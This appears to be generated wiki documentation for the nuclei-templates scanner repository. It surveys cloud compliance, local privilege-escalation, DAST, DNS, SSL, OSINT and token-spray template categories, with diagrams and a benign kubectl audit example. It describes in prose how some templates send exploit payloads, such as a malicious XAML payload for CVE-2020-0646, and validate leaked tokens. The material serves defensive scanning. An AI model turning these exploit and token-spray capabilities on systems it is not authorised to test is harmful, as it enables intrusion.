- [http/cves/2024/CVE-2024-8503.yaml](http/cves/2024/CVE-2024-8503.yaml)
- [http/cves/2025/CVE-2025-11750.yaml](http/cves/2025/CVE-2025-11750.yaml)
- [http/cves/2025/CVE-2025-34038.yaml](http/cves/2025/CVE-2025-34038.yaml)
- [http/cves/2025/CVE-2025-53770.yaml](http/cves/2025/CVE-2025-53770.yaml)
- [http/cves/2025/CVE-2025-53771.yaml](http/cves/2025/CVE-2025-53771.yaml)
- [http/cves/2025/CVE-2025-8943.yaml](http/cves/2025/CVE-2025-8943.yaml)
- [http/exposed-panels/connectwise-panel.yaml](http/exposed-panels/connectwise-panel.yaml)
- [http/exposed-panels/craftercms-panel.yaml](http/exposed-panels/craftercms-panel.yaml)
- [http/exposed-panels/matomo-panel.yaml](http/exposed-panels/matomo-panel.yaml)
- [http/exposed-panels/open-web-analytics-panel.yaml](http/exposed-panels/open-web-analytics-panel.yaml)
- [http/misconfiguration/installer/moosocial-installer.yaml](http/misconfiguration/installer/moosocial-installer.yaml)
- [http/technologies/adfs-detect.yaml](http/technologies/adfs-detect.yaml)
- [http/technologies/torchserve-detect.yaml](http/technologies/torchserve-detect.yaml)

</details>



This section provides a high-level overview of the specialized template categories within the nuclei-templates repository that are not covered in other dedicated sections. These categories address specific security concerns and techniques across various domains including cloud infrastructure, local systems, dynamic application security testing (DAST), DNS/SSL threat detection, open-source intelligence (OSINT), token validation, and scan profile configurations.

Each specialized category leverages unique template engines, protocols, or detection methodologies to deliver focused and highly effective security scanning capabilities. For comprehensive technical details, parameters, and usage examples, refer to each linked child page where these categories are explored in depth.

---

## Cloud Security Templates

Cloud security templates cover over 660 distinct detection rules spanning major cloud service providers such as AWS, Azure, Google Cloud Platform (GCP), Alibaba Cloud, as well as Kubernetes clusters. These templates use a code-based engine that executes cloud-native CLI commands (e.g., `aws cli`, `kubectl`, `gcloud`) to interact with cloud APIs, enabling action-based compliance checks rather than simple HTTP probing.

Key security assurance areas include critical compliance verifications like IMDSv2 enforcement, encryption status, Identity and Access Management (IAM) policies, and network segmentation policies. The multi-provider support and modular design allow these templates to be composable and effective across hybrid or multi-cloud environments.

For details, see [Cloud Security Templates](#6.1).

---

## Local System Audit and Privilege Escalation

This category comprises templates designed for local system security auditing across Linux, Windows, and macOS platforms. The templates utilize code-based engines to execute shell scripts such as Bash or PowerShell, enabling runtime environment inspection and privilege escalation detection.

Compliance frameworks like CIS (Center for Internet Security) and KISA (Korea Internet & Security Agency) are supported, which guide the audit logic and policy checks. Additionally, file-based audit templates check configuration files on network devices and appliances from vendors like Cisco, pfSense, and FortiGate, broadening the auditing scope to network infrastructure security.

For details, see [Local System Audit and Privilege Escalation](#6.2).

---

## DAST, DNS, and SSL Templates

The Dynamic Application Security Testing (DAST) templates specialize in fuzzing and probing web applications for a broad spectrum of vulnerabilities such as Cross-Site Scripting (XSS), SQL Injection (SQLi), Server-Side Template Injection (SSTI), Server-Side Request Forgery (SSRF), and Local File Inclusion (LFI). Separate AI security testing templates target attacks like prompt injection and safety bypass scenarios.

DNS-focused templates enable subdomain takeover detection and SaaS service reconnaissance by analyzing DNS records such as CNAMEs and MX entries. SSL/TLS templates provide certificate validation capabilities, including checks for expired, self-signed, or vulnerable encryption protocols, enhancing the detection of cryptographic weaknesses.

For details, see [DAST, DNS, and SSL Templates](#6.3).

---

## OSINT, Token Spray, and Scan Profiles

OSINT templates support user enumeration and phishing detection with hundreds of pre-built templates focused on social media platforms, email platforms, and online services. Token spray templates validate over 240+ API keys and tokens across major cloud and SaaS providers, identifying leaked or weak credentials.

The scan profiles system encapsulates predefined YAML files that configure targeted scanning workflows for diverse goals such as vulnerability discovery (`recommended.yml`), key exposure (`kev.yml`), and compliance enforcement (`compliance.yml`). These profiles unify multiple template categories into cohesive scanning strategies adaptable to different operational needs.

For details, see [OSINT, Token Spray, and Scan Profiles](#6.4).

---

## Diagram: Specialized Categories to Key Template Engines

```mermaid
graph TD
  NATURAL_LANG_SPACE[("Natural Language Security Domains")]
  CODE_ENTITY_SPACE[("Template Engine & Code Entities")]

  NATURAL_LANG_SPACE -->|Cloud APIs| CODE_ENTITY_SPACE["cloud/kubernetes/ security-compliance/*.yaml"]
  NATURAL_LANG_SPACE -->|Local Audit Scripts| CODE_ENTITY_SPACE["local/audit/bash-ps-templates/*.yaml"]
  NATURAL_LANG_SPACE -->|DAST Fuzzing| CODE_ENTITY_SPACE["http/dast/*.yaml"]
  NATURAL_LANG_SPACE -->|DNS & SSL Checks| CODE_ENTITY_SPACE["dns/*.yaml"]
  NATURAL_LANG_SPACE -->|OSINT & Tokens| CODE_ENTITY_SPACE["osint/*.yaml","token-spray/*.yaml"]
  NATURAL_LANG_SPACE -->|Scan Profiles| CODE_ENTITY_SPACE["profiles/*.yml"]
```

---

## Relation Overview: Specialized Categories Within the Repository Structure

```mermaid
graph LR
  S1["Specialized Template Categories (Section 6)"]
  S1 --> CS["6.1 Cloud Security Templates"]
  S1 --> LA["6.2 Local System Audit & Privilege Escalation"]
  S1 --> DAST["6.3 DAST, DNS, and SSL Templates"]
  S1 --> OSINT["6.4 OSINT, Token Spray, and Scan Profiles"]

  CS --> CSEC["Cloud APIs via aws cli, kubectl, gcloud"]
  LA --> LSCRIPT["Bash/PowerShell Engines, CIS & KISA Frameworks"]
  DAST --> DASTFUZZ["Web Vulnerability Fuzzing, AI Security Testing"]
  DAST --> DNSCHECK["DNS Subdomain and SaaS Detection"]
  DAST --> SSLVALID["SSL/TLS Validation Templates"]
  OSINT --> OSINTENUM["User Enumeration, Phishing Templates"]
  OSINT --> TOKSPRAY["API Token Validation Templates"]
  OSINT --> SCANPROF["Predefined Scan Profiles YAML Configs"]
```

---

## Summary

The specialized template categories enrich the nuclei-templates repository with focused scanning capabilities addressing complex and evolving security domains. By modularizing these categories, the repository supports tailored workflows integrating cloud compliance, OS system auditing, application fuzzing, DNS/SSL inspection, and threat intelligence token validations.

Navigating through these categories with their respective child pages will provide thorough operational insights and technical guidance for effective usage and contribution.

---

## Child Page References

- [Cloud Security Templates](#6.1)
- [Local System Audit and Privilege Escalation](#6.2)
- [DAST, DNS, and SSL Templates](#6.3)
- [OSINT, Token Spray, and Scan Profiles](#6.4)

---

**Sources:**   
- `cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml` (cloud engine examples)  
- `dns/azure-takeover-detection.yaml` (DNS takeover template)  
- `dns/dns-saas-service-detection.yaml` (DNS SaaS service detection)  
- `dns/mx-service-detector.yaml` (MX email service detection)  
- `headless/prototype-pollution-check.yaml` (DAST fuzzing example)  
- `http/cves/`* (vulnerability detection templates illustrating DAST applications)

---

# Page: Cloud Security Templates

# Cloud Security Templates

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [cloud/aws/cloudformation/stack-notification-disabled.yaml](cloud/aws/cloudformation/stack-notification-disabled.yaml)
- [cloud/aws/cloudformation/stack-policy-not-inuse.yaml](cloud/aws/cloudformation/stack-policy-not-inuse.yaml)
- [cloud/aws/cloudformation/stack-termination-disabled.yaml](cloud/aws/cloudformation/stack-termination-disabled.yaml)
- [cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml](cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml)
- [cloud/kubernetes/security-compliance/k8s-apiserver-token-auth-file.yaml](cloud/kubernetes/security-compliance/k8s-apiserver-token-auth-file.yaml)
- [code/cves/2019/CVE-2019-0604.yaml](code/cves/2019/CVE-2019-0604.yaml)
- [code/cves/2019/CVE-2019-14287.yaml](code/cves/2019/CVE-2019-14287.yaml)
- [code/cves/2020/CVE-2020-0646.yaml](code/cves/2020/CVE-2020-0646.yaml)
- [code/cves/2020/CVE-2020-13935.yaml](code/cves/2020/CVE-2020-13935.yaml)
- [code/cves/2021/CVE-2021-3156.yaml](code/cves/2021/CVE-2021-3156.yaml)
- [code/cves/2023/CVE-2023-2986.yaml](code/cves/2023/CVE-2023-2986.yaml)
- [code/cves/2023/CVE-2023-49105.yaml](code/cves/2023/CVE-2023-49105.yaml)
- [code/cves/2023/CVE-2023-4911.yaml](code/cves/2023/CVE-2023-4911.yaml)
- [code/cves/2023/CVE-2023-6246.yaml](code/cves/2023/CVE-2023-6246.yaml)
- [code/cves/2024/CVE-2024-10443.yaml](code/cves/2024/CVE-2024-10443.yaml)
- [code/cves/2024/CVE-2024-9487.yaml](code/cves/2024/CVE-2024-9487.yaml)
- [http/cves/2021/CVE-2021-30116.yaml](http/cves/2021/CVE-2021-30116.yaml)
- [http/cves/2022/CVE-2022-48323.yaml](http/cves/2022/CVE-2022-48323.yaml)
- [http/cves/2023/CVE-2023-3519.yaml](http/cves/2023/CVE-2023-3519.yaml)
- [http/cves/2023/CVE-2023-6655.yaml](http/cves/2023/CVE-2023-6655.yaml)
- [http/cves/2024/CVE-2024-13979.yaml](http/cves/2024/CVE-2024-13979.yaml)
- [http/cves/2024/CVE-2024-48360.yaml](http/cves/2024/CVE-2024-48360.yaml)
- [http/cves/2024/CVE-2024-6049.yaml](http/cves/2024/CVE-2024-6049.yaml)
- [http/cves/2025/CVE-2025-11750.yaml](http/cves/2025/CVE-2025-11750.yaml)
- [http/cves/2025/CVE-2025-34038.yaml](http/cves/2025/CVE-2025-34038.yaml)
- [http/cves/2025/CVE-2025-53770.yaml](http/cves/2025/CVE-2025-53770.yaml)
- [http/cves/2025/CVE-2025-53771.yaml](http/cves/2025/CVE-2025-53771.yaml)
- [http/exposed-panels/friendica-panel.yaml](http/exposed-panels/friendica-panel.yaml)
- [http/exposed-panels/nexpose-panel.yaml](http/exposed-panels/nexpose-panel.yaml)
- [http/osint/user-enumeration/smugmug.yaml](http/osint/user-enumeration/smugmug.yaml)
- [http/osint/user-enumeration/tumblr.yaml](http/osint/user-enumeration/tumblr.yaml)

</details>



The Cloud Security Template system within the `nuclei-templates` repository provides a comprehensive suite of 663 templates designed to audit and secure cloud infrastructure. This system covers major cloud service providers (CSPs) including AWS, Azure, GCP, and Alibaba Cloud, as well as container orchestration platforms like Kubernetes. Unlike standard HTTP templates, these leverage a specialized code-based engine to interact directly with cloud APIs and CLI tools to verify compliance, encryption, and IAM configurations.

## Multi-Provider Coverage Model

The repository organizes cloud templates by provider and service, ensuring deep coverage of infrastructure-as-code (IaC) and live resource configurations. The templates are categorized to address specific security pillars:

*   **Identity and Access Management (IAM):** Detecting overly permissive roles, anonymous access, and missing MFA.
*   **Data Encryption:** Verifying encryption-at-rest for storage buckets (S3, GCS), databases (RDS), and disk volumes.
*   **Network Security:** Auditing security groups, firewall rules, and VPC configurations for exposed services.
*   **Compliance & Governance:** Checking for resource termination protection, logging (CloudTrail), and monitoring.

### Cloud Architecture Data Flow

The following diagram illustrates how Nuclei executes cloud templates by bridging the YAML definitions to the underlying system CLI tools.

**Cloud Template Execution Flow**

```mermaid
graph TD
    subgraph "Nuclei Engine"
        T["YAML Template"] -- "Parse 'code' block" --> E["Code Engine"]
        V["Variables"] -- "Inject context" --> E
    end

    subgraph "System Environment"
        E -- "Execute sh/bash" --> CLI["Cloud CLI Tools"]
        CLI -- "aws cli" --> AWS["AWS Cloud"]
        CLI -- "kubectl" --> K8S["Kubernetes API"]
        CLI -- "gcloud" --> GCP["GCP Cloud"]
    end

    subgraph "Logic Validation"
        AWS -- "JSON Response" --> M["Matchers"]
        K8S -- "JSON/Text" --> M
        M -- "DSL/Word Check" --> R["Security Finding"]
    end
```

**Sources:**
* [cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml:22-30]()
* [cloud/aws/cloudformation/stack-termination-disabled.yaml:1-10]()

## Code-Based Template Engine

Cloud templates primarily utilize the `code` protocol rather than `http` or `network`. This allows the templates to execute shell commands (sh/bash) or Python scripts to query the state of cloud resources.

### Implementation Pattern
A typical cloud template uses the `self-contained: true` flag [cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml:21-21]() and defines a `code` block with specific engines.

| Engine Type | Primary Use Case | Example Command |
| :--- | :--- | :--- |
| `sh` / `bash` | Quick API queries and compliance checks | `kubectl get pods ...` |
| `py` / `python3` | Complex logic, pagination, or multi-step API orchestration | `import requests; ...` |

### Data Flow in Cloud Templates

```mermaid
sequenceDiagram
    participant Template as "YAML Template (cloud/k8s)"
    participant Engine as "Nuclei Code Engine"
    participant CLI as "System CLI (kubectl/aws)"
    participant Matcher as "Nuclei Matcher Logic"

    Template->>Engine: Load 'source' script
    Template->>Engine: Inject 'variables' (e.g., {{argument}})
    Engine->>CLI: Execute command with arguments
    CLI-->>Engine: Return Stdout/Stderr
    Engine->>Matcher: Forward output for evaluation
    Matcher->>Matcher: Apply 'negative: true' or 'contains'
    Note over Matcher: If match, trigger Security Finding
```

**Sources:**
* [cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml:18-45]()
* [code/cves/2021/CVE-2021-3156.yaml:33-46]()

## Key Compliance & Security Checks

The cloud suite focuses on critical misconfigurations that lead to lateral movement or data exfiltration.

### Kubernetes Security
Templates for Kubernetes audit the API server, kubelet, and network policies. For example, the `k8s-apiserver-anonymous-access` template [cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml:1-7]() checks if the `--anonymous-auth=false` flag is missing from the API server's startup command.

*   **Token Auth Files:** Checking for insecure token-based authentication [cloud/kubernetes/security-compliance/k8s-apiserver-token-auth-file.yaml:1-10]().
*   **RBAC:** Auditing for cluster-admin roles assigned to default service accounts.

### AWS CloudFormation & Infrastructure
AWS templates often target CloudFormation stack configurations to ensure security best practices are baked into the deployment:
*   **Termination Protection:** Ensuring `stack-termination-disabled` is not set to false [cloud/aws/cloudformation/stack-termination-disabled.yaml:1-5]().
*   **Notification:** Checking if SNS notifications are enabled for stack changes [cloud/aws/cloudformation/stack-notification-disabled.yaml:1-5]().

### Metadata Service (IMDSv2)
Templates audit EC2 instances to ensure the Instance Metadata Service (IMDS) is forced to Version 2 (Session-oriented), preventing SSRF-based credential theft.

## Technical Implementation Example: Kubernetes API Audit

The implementation below demonstrates how a cloud template queries the live cluster state and uses matchers to identify a failure to follow security hardening guides.

```yaml
# Simplified from k8s-apiserver-anonymous-access.yaml
variables:
  argument: "--anonymous-auth=false"

code:
  - engine:
      - sh
      - bash
    source: |
      kubectl get pods -n kube-system -l component=kube-apiserver -o jsonpath="{.items[*].spec.containers[*].command}"
    matchers:
      - type: word
        words:
          - "{{argument}}"
        negative: true # If the argument is NOT found, it's a security risk
```

**Sources:**
* [cloud/kubernetes/security-compliance/k8s-apiserver-anonymous-access.yaml:18-39]()
* [cloud/aws/cloudformation/stack-policy-not-inuse.yaml:1-10]()

---

# Page: Local System Audit and Privilege Escalation

# Local System Audit and Privilege Escalation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [code/cves/2014/CVE-2014-0160.yaml](code/cves/2014/CVE-2014-0160.yaml)
- [code/cves/2019/CVE-2019-0604.yaml](code/cves/2019/CVE-2019-0604.yaml)
- [code/cves/2019/CVE-2019-14287.yaml](code/cves/2019/CVE-2019-14287.yaml)
- [code/cves/2020/CVE-2020-0646.yaml](code/cves/2020/CVE-2020-0646.yaml)
- [code/cves/2020/CVE-2020-13935.yaml](code/cves/2020/CVE-2020-13935.yaml)
- [code/cves/2021/CVE-2021-3156.yaml](code/cves/2021/CVE-2021-3156.yaml)
- [code/cves/2023/CVE-2023-2986.yaml](code/cves/2023/CVE-2023-2986.yaml)
- [code/cves/2023/CVE-2023-49105.yaml](code/cves/2023/CVE-2023-49105.yaml)
- [code/cves/2023/CVE-2023-4911.yaml](code/cves/2023/CVE-2023-4911.yaml)
- [code/cves/2023/CVE-2023-6246.yaml](code/cves/2023/CVE-2023-6246.yaml)
- [code/cves/2024/CVE-2024-10443.yaml](code/cves/2024/CVE-2024-10443.yaml)
- [code/cves/2024/CVE-2024-47575.yaml](code/cves/2024/CVE-2024-47575.yaml)
- [code/cves/2024/CVE-2024-9487.yaml](code/cves/2024/CVE-2024-9487.yaml)
- [code/cves/2025/CVE-2025-9242.yaml](code/cves/2025/CVE-2025-9242.yaml)
- [file/audit/cisco/configure-aaa-service.yaml](file/audit/cisco/configure-aaa-service.yaml)
- [file/audit/cisco/configure-service-timestamps-debug.yaml](file/audit/cisco/configure-service-timestamps-debug.yaml)
- [file/audit/cisco/configure-service-timestamps-logmessages.yaml](file/audit/cisco/configure-service-timestamps-logmessages.yaml)
- [file/audit/cisco/disable-ip-source-route.yaml](file/audit/cisco/disable-ip-source-route.yaml)
- [file/audit/cisco/disable-pad-service.yaml](file/audit/cisco/disable-pad-service.yaml)
- [file/audit/cisco/enable-secret-for-user-and-password.yaml](file/audit/cisco/enable-secret-for-user-and-password.yaml)
- [file/audit/cisco/logging-enable.yaml](file/audit/cisco/logging-enable.yaml)
- [file/audit/cisco/set-and-secure-passwords.yaml](file/audit/cisco/set-and-secure-passwords.yaml)
- [file/audit/fortigate/remote-auth-timeout.yaml](file/audit/fortigate/remote-auth-timeout.yaml)
- [file/audit/pfsense/configure-dns-server.yaml](file/audit/pfsense/configure-dns-server.yaml)
- [file/audit/pfsense/configure-session-timeout.yaml](file/audit/pfsense/configure-session-timeout.yaml)
- [file/audit/pfsense/enable-https-protocol.yaml](file/audit/pfsense/enable-https-protocol.yaml)
- [file/audit/pfsense/known-default-account.yaml](file/audit/pfsense/known-default-account.yaml)
- [file/audit/pfsense/password-protected-consolemenu.yaml](file/audit/pfsense/password-protected-consolemenu.yaml)
- [file/audit/pfsense/set-hostname.yaml](file/audit/pfsense/set-hostname.yaml)
- [http/cves/2005/CVE-2005-3128.yaml](http/cves/2005/CVE-2005-3128.yaml)
- [http/cves/2007/CVE-2007-2449.yaml](http/cves/2007/CVE-2007-2449.yaml)
- [http/cves/2012/CVE-2012-4547.yaml](http/cves/2012/CVE-2012-4547.yaml)
- [http/cves/2014/CVE-2014-100004.yaml](http/cves/2014/CVE-2014-100004.yaml)
- [http/cves/2015/CVE-2015-6477.yaml](http/cves/2015/CVE-2015-6477.yaml)
- [http/cves/2018/CVE-2018-10088.yaml](http/cves/2018/CVE-2018-10088.yaml)
- [http/cves/2018/CVE-2018-11138.yaml](http/cves/2018/CVE-2018-11138.yaml)
- [http/cves/2018/CVE-2018-17173.yaml](http/cves/2018/CVE-2018-17173.yaml)
- [http/cves/2019/CVE-2019-1003000.yaml](http/cves/2019/CVE-2019-1003000.yaml)
- [http/cves/2019/CVE-2019-18952.yaml](http/cves/2019/CVE-2019-18952.yaml)
- [http/cves/2021/CVE-2021-3018.yaml](http/cves/2021/CVE-2021-3018.yaml)
- [http/cves/2021/CVE-2021-37291.yaml](http/cves/2021/CVE-2021-37291.yaml)
- [http/cves/2021/CVE-2021-37292.yaml](http/cves/2021/CVE-2021-37292.yaml)
- [http/cves/2021/CVE-2021-42565.yaml](http/cves/2021/CVE-2021-42565.yaml)
- [http/cves/2021/CVE-2021-44260.yaml](http/cves/2021/CVE-2021-44260.yaml)
- [http/cves/2022/CVE-2022-31704.yaml](http/cves/2022/CVE-2022-31704.yaml)
- [http/cves/2022/CVE-2022-31706.yaml](http/cves/2022/CVE-2022-31706.yaml)
- [http/cves/2023/CVE-2023-2813.yaml](http/cves/2023/CVE-2023-2813.yaml)
- [http/cves/2023/CVE-2023-38433.yaml](http/cves/2023/CVE-2023-38433.yaml)
- [http/cves/2023/CVE-2023-39598.yaml](http/cves/2023/CVE-2023-39598.yaml)
- [http/cves/2023/CVE-2023-50094.yaml](http/cves/2023/CVE-2023-50094.yaml)
- [http/cves/2023/CVE-2023-6549.yaml](http/cves/2023/CVE-2023-6549.yaml)
- [http/cves/2024/CVE-2024-2862.yaml](http/cves/2024/CVE-2024-2862.yaml)
- [http/cves/2024/CVE-2024-42009.yaml](http/cves/2024/CVE-2024-42009.yaml)
- [http/cves/2024/CVE-2024-45293.yaml](http/cves/2024/CVE-2024-45293.yaml)
- [http/cves/2025/CVE-2025-1023.yaml](http/cves/2025/CVE-2025-1023.yaml)
- [http/cves/2025/CVE-2025-25034.yaml](http/cves/2025/CVE-2025-25034.yaml)
- [http/cves/2025/CVE-2025-34023.yaml](http/cves/2025/CVE-2025-34023.yaml)
- [http/cves/2025/CVE-2025-4396.yaml](http/cves/2025/CVE-2025-4396.yaml)
- [http/exposed-panels/friendica-panel.yaml](http/exposed-panels/friendica-panel.yaml)

</details>



This section details the specialized templates designed for auditing local system configurations and identifying privilege escalation vulnerabilities. Unlike remote web application scanning, these templates often leverage the `code` engine to execute scripts (Bash, PowerShell, Python) directly on a target or analyze exported configuration files from network appliances.

## Code-Based System Auditing

Nuclei utilizes a powerful `code` protocol engine that allows templates to execute complex logic using system-native interpreters. This is primarily used for deep system auditing and identifying vulnerabilities that require local execution context, such as memory corruption or logic flaws in system binaries.

### Implementation and Data Flow

The `code` engine supports multiple interpreters including `py` (Python 3), `sh` (Bash), and `ps1` (PowerShell). Data flows from template `variables` into the script environment via environment variables or direct injection, and the script's `stdout` is captured for matching.

| Component | Role | Code Reference |
|-----------|------|----------------|
| `engine` | Defines the interpreter (e.g., `python3`, `sh`) | [code/cves/2025/CVE-2025-9242.yaml:34-36]() |
| `source` | The actual script logic executed by the engine | [code/cves/2025/CVE-2025-9242.yaml:37-38]() |
| `matchers` | DSL or word matchers applied to script output | [code/cves/2020/CVE-2020-0646.yaml:101-108]() |

### Privilege Escalation Detection

Templates in this category focus on well-known local vulnerabilities such as `Sudo` flaws (e.g., CVE-2019-14287, CVE-2021-3156) and glibc buffer overflows (e.g., CVE-2023-4911 "Looney Tunables"). These templates typically check for the presence of vulnerable binary versions or attempt safe proof-of-concept executions to verify the flaw.

**Example Logic for RCE/PrivEsc:**
In [code/cves/2020/CVE-2020-0646.yaml:36-69](), the template uses Python to construct a SOAP request containing a malicious XAML payload to exploit .NET Framework injection. It retrieves target information from environment variables like `os.getenv('RootURL')` [code/cves/2020/CVE-2020-0646.yaml:48]().

**Sources:**
- [code/cves/2025/CVE-2025-9242.yaml:33-52]()
- [code/cves/2020/CVE-2020-0646.yaml:33-108]()
- [code/cves/2019/CVE-2019-0604.yaml:35-112]()

---

## File-Based Configuration Auditing

Nuclei provides a dedicated `file` protocol for auditing the configuration files of network devices and operating systems. This is essential for compliance auditing against frameworks like CIS (Center for Internet Security) or KISA.

### Network Appliance Auditing (Cisco, pfSense, FortiGate)

Templates analyze exported configuration files (e.g., `.conf`, `.xml`) to ensure security best practices are followed.

#### Cisco IOS Audit
Cisco templates search for missing security commands by using `negative: true` matchers. If a required security hardening command is NOT found in the configuration, the template triggers.

*   **IP Source-Route:** Checks for the absence of `no ip source-route` [file/audit/cisco/disable-ip-source-route.yaml:22-27]().
*   **PAD Service:** Detects if the PAD service is enabled by checking for the lack of `no service pad` [file/audit/cisco/disable-pad-service.yaml:21-26]().
*   **Logging:** Verifies `logging enable` is present in the configuration [file/audit/cisco/logging-enable.yaml:22-25]().

#### pfSense and FortiGate Audit
Templates for pfSense typically audit XML-based configuration exports.
*   **Protocol Security:** Ensures the Web Admin portal is set to HTTPS by matching `<protocol>https</protocol>` within the `<webgui>` tags [file/audit/pfsense/enable-https-protocol.yaml:23-30]().
*   **Timeout Settings:** Audits FortiGate configurations for `remote-auth-timeout` settings to prevent session hijacking.

### Configuration Audit Data Flow

The following diagram illustrates how the `file` engine processes configuration audits.

**Configuration Audit Logic Flow**
```mermaid
graph TD
    subgraph "Input Space"
        A["Config File (.conf, .xml)"]
    end

    subgraph "Nuclei File Engine"
        B["file_protocol_handler"]
        C["extensions_filter"]
        D["matcher_engine"]
    end

    subgraph "Logic Patterns"
        E["Positive Match (Must Exist)"]
        F["Negative Match (Must NOT Exist)"]
    end

    A --> B
    B --> C
    C --> D
    D --> E
    D --> F
    E --> G["Compliance Pass/Fail"]
    F --> G
```

**Sources:**
- [file/audit/cisco/disable-ip-source-route.yaml:1-32]()
- [file/audit/cisco/disable-pad-service.yaml:1-31]()
- [file/audit/pfsense/enable-https-protocol.yaml:1-37]()
- [file/audit/cisco/logging-enable.yaml:1-31]()

---

## Technical Architecture: Code Engine vs. File Engine

The repository distinguishes between active execution (Code) and passive analysis (File).

### Code Entity Association

The following diagram bridges the natural language requirements (Audit/Exploit) to the specific YAML entities and engines used in the codebase.

**Entity Mapping Diagram**
```mermaid
graph LR
    subgraph "Natural Language Space"
        RCE["Remote Code Execution"]
        LPE["Local Privilege Escalation"]
        Hardening["System Hardening Audit"]
    end

    subgraph "Code Entity Space"
        direction TB
        PyEng["engine: py"]
        ShEng["engine: sh"]
        FileProt["protocol: file"]
        
        subgraph "Key Templates"
            CVE_2025_9242["CVE-2025-9242.yaml"]
            CVE_2020_0646["CVE-2020-0646.yaml"]
            CIS_Audit["disable-ip-source-route.yaml"]
        end
    end

    RCE --> CVE_2025_9242
    RCE --> CVE_2020_0646
    LPE --> PyEng
    LPE --> ShEng
    Hardening --> FileProt
    
    CVE_2025_9242 --> PyEng
    CVE_2020_0646 --> PyEng
    CIS_Audit --> FileProt
```

### Key Differences Table

| Feature | Code Engine (`code`) | File Engine (`file`) |
| :--- | :--- | :--- |
| **Primary Use** | Vulnerability Exploitation / RCE | Compliance / Configuration Audit |
| **Execution** | Active (Runs scripts) | Passive (Parses text) |
| **Target** | Live System / Network Service | Config Exports / Local Files |
| **Interpreters** | `python3`, `bash`, `powershell` | N/A (Regex/Word Matchers) |
| **Example** | `CVE-2025-9242` (WatchGuard IKEv2) | `enable-https-protocol` (pfSense) |

**Sources:**
- [code/cves/2025/CVE-2025-9242.yaml:33-36]()
- [code/cves/2020/CVE-2020-0646.yaml:36-39]()
- [file/audit/pfsense/enable-https-protocol.yaml:19-21]()
- [file/audit/cisco/disable-ip-source-route.yaml:18-20]()

---

# Page: DAST, DNS, and SSL Templates

# DAST, DNS, and SSL Templates

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [dast/vulnerabilities/csti/angular-client-side-template-injection.yaml](dast/vulnerabilities/csti/angular-client-side-template-injection.yaml)
- [dast/vulnerabilities/rfi/generic-rfi.yaml](dast/vulnerabilities/rfi/generic-rfi.yaml)
- [dast/vulnerabilities/xss/dom-xss.yaml](dast/vulnerabilities/xss/dom-xss.yaml)
- [dast/vulnerabilities/xxe/generic-xxe.yaml](dast/vulnerabilities/xxe/generic-xxe.yaml)
- [dns/azure-takeover-detection.yaml](dns/azure-takeover-detection.yaml)
- [dns/detect-dangling-cname.yaml](dns/detect-dangling-cname.yaml)
- [dns/dmarc-detect.yaml](dns/dmarc-detect.yaml)
- [dns/dns-rebinding.yaml](dns/dns-rebinding.yaml)
- [dns/dns-saas-service-detection.yaml](dns/dns-saas-service-detection.yaml)
- [dns/dns-waf-detect.yaml](dns/dns-waf-detect.yaml)
- [dns/dnssec-detection.yaml](dns/dnssec-detection.yaml)
- [dns/ec2-detection.yaml](dns/ec2-detection.yaml)
- [dns/elasticbeanstalk-takeover.yaml](dns/elasticbeanstalk-takeover.yaml)
- [dns/mx-fingerprint.yaml](dns/mx-fingerprint.yaml)
- [dns/mx-service-detector.yaml](dns/mx-service-detector.yaml)
- [dns/nameserver-fingerprint.yaml](dns/nameserver-fingerprint.yaml)
- [dns/ptr-fingerprint.yaml](dns/ptr-fingerprint.yaml)
- [dns/servfail-refused-hosts.yaml](dns/servfail-refused-hosts.yaml)
- [dns/spoofable-spf-records-ptr.yaml](dns/spoofable-spf-records-ptr.yaml)
- [dns/txt-fingerprint.yaml](dns/txt-fingerprint.yaml)
- [dns/worksites-detection.yaml](dns/worksites-detection.yaml)
- [file/android/adb-backup-enabled.yaml](file/android/adb-backup-enabled.yaml)
- [file/android/content-scheme.yaml](file/android/content-scheme.yaml)
- [file/android/debug-enabled.yaml](file/android/debug-enabled.yaml)
- [headless/dvwa-headless-automatic-login.yaml](headless/dvwa-headless-automatic-login.yaml)
- [headless/extract-urls.yaml](headless/extract-urls.yaml)
- [headless/headless-open-redirect.yaml](headless/headless-open-redirect.yaml)
- [headless/postmessage-outgoing-tracker.yaml](headless/postmessage-outgoing-tracker.yaml)
- [headless/postmessage-tracker.yaml](headless/postmessage-tracker.yaml)
- [headless/prototype-pollution-check.yaml](headless/prototype-pollution-check.yaml)
- [headless/screenshot.yaml](headless/screenshot.yaml)
- [headless/technologies/js-libraries-detect.yaml](headless/technologies/js-libraries-detect.yaml)
- [headless/technologies/sap-spartacus.yaml](headless/technologies/sap-spartacus.yaml)
- [headless/window-name-domxss.yaml](headless/window-name-domxss.yaml)
- [http/cves/2021/CVE-2021-42063.yaml](http/cves/2021/CVE-2021-42063.yaml)
- [http/cves/2022/CVE-2022-36553.yaml](http/cves/2022/CVE-2022-36553.yaml)
- [http/cves/2023/CVE-2023-0297.yaml](http/cves/2023/CVE-2023-0297.yaml)
- [http/cves/2023/CVE-2023-0669.yaml](http/cves/2023/CVE-2023-0669.yaml)
- [http/cves/2023/CVE-2023-38192.yaml](http/cves/2023/CVE-2023-38192.yaml)
- [http/cves/2023/CVE-2023-43654.yaml](http/cves/2023/CVE-2023-43654.yaml)
- [http/cves/2023/CVE-2023-47211.yaml](http/cves/2023/CVE-2023-47211.yaml)
- [http/cves/2023/CVE-2023-6275.yaml](http/cves/2023/CVE-2023-6275.yaml)
- [http/cves/2023/CVE-2023-6568.yaml](http/cves/2023/CVE-2023-6568.yaml)
- [http/cves/2024/CVE-2024-0204.yaml](http/cves/2024/CVE-2024-0204.yaml)
- [http/cves/2024/CVE-2024-0305.yaml](http/cves/2024/CVE-2024-0305.yaml)
- [http/cves/2024/CVE-2024-1709.yaml](http/cves/2024/CVE-2024-1709.yaml)
- [http/cves/2024/CVE-2024-21644.yaml](http/cves/2024/CVE-2024-21644.yaml)
- [http/cves/2024/CVE-2024-25852.yaml](http/cves/2024/CVE-2024-25852.yaml)
